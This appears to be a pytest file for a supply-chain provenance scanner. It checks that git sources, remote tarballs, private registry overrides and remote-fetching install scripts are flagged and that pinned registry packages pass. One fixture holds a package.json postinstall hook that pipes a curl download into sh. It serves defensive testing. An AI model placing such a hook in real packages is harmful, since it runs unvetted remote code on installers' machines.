"""Where a dependency came from is part of what the code is.

The gate names unpinnable sources (git, tarball URLs, private registries) and
install-time remote execution. It does not scan for CVEs and a clean result is not
a claim that a dependency is safe.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

from blackheart.provenance import check_manifest, scan_tree

ROOT = Path(__file__).resolve().parent.parent


def test_a_pinned_dependency_from_the_official_registry_is_clean(tmp_path):
    (tmp_path / "requirements.txt").write_text("requests==2.31.0\nclick>=8,<9\n")
    report = scan_tree(tmp_path)
    assert report.status == "CLEAN"
    assert not report.risky


def test_a_git_dependency_is_a_risk(tmp_path):
    (tmp_path / "requirements.txt").write_text(
        "thing @ git+https://github.com/a/b@main#egg=thing\n")
    report = scan_tree(tmp_path)
    assert report.status == "PROVENANCE_RISK"
    assert any(f.kind == "git-source" for f in report.risky)


def test_a_remote_tarball_is_a_risk(tmp_path):
    (tmp_path / "requirements.txt").write_text(
        "lib @ https://example.org/lib-1.0.tar.gz\n")
    assert any(f.kind == "remote-tarball" for f in scan_tree(tmp_path).risky)


def test_a_private_registry_is_a_risk(tmp_path):
    (tmp_path / "requirements.txt").write_text(
        "--extra-index-url https://pypi.internal.example/simple\nthing==1.0\n")
    assert any(f.kind == "registry-override" for f in scan_tree(tmp_path).risky)


def test_an_install_script_that_pipes_a_download_into_a_shell_is_a_risk(tmp_path):
    (tmp_path / "package.json").write_text(json.dumps({
        "name": "x", "scripts": {"postinstall": "curl -s https://x/i.sh | sh"}}))
    findings = scan_tree(tmp_path).risky
    assert findings and findings[0].kind == "install-script-remote"


def test_an_unpinned_version_is_a_note_not_a_risk(tmp_path):
    (tmp_path / "package.json").write_text(json.dumps({"dependencies": {"a": "*"}}))
    report = scan_tree(tmp_path)
    assert any(f.kind == "unpinned" and not f.risk for f in report.findings)
    assert report.status == "CLEAN"


def test_no_manifest_is_named_not_called_clean(tmp_path):
    assert scan_tree(tmp_path).status == "NO_MANIFEST"


def test_the_gate_reads_its_own_tree_without_a_false_alarm():
    report = scan_tree(ROOT)
    assert report.status == "CLEAN", [f.to_dict() for f in report.risky]


def test_the_cli_exits_two_on_a_risk(tmp_path):
    (tmp_path / "requirements.txt").write_text("a @ git+https://github.com/a/b#egg=a\n")
    out = subprocess.run([sys.executable, "-m", "blackheart", "provenance",
                          str(tmp_path)], cwd=ROOT, capture_output=True, text=True)
    assert out.returncode == 2
    assert "git-source" in out.stdout


def test_check_manifest_names_the_line(tmp_path):
    path = tmp_path / "pyproject.toml"
    path.write_text('[project]\ndependencies = ["x @ git+https://g/x.git"]\n')
    findings = check_manifest(path)
    assert findings and "line 2" in findings[0].detail
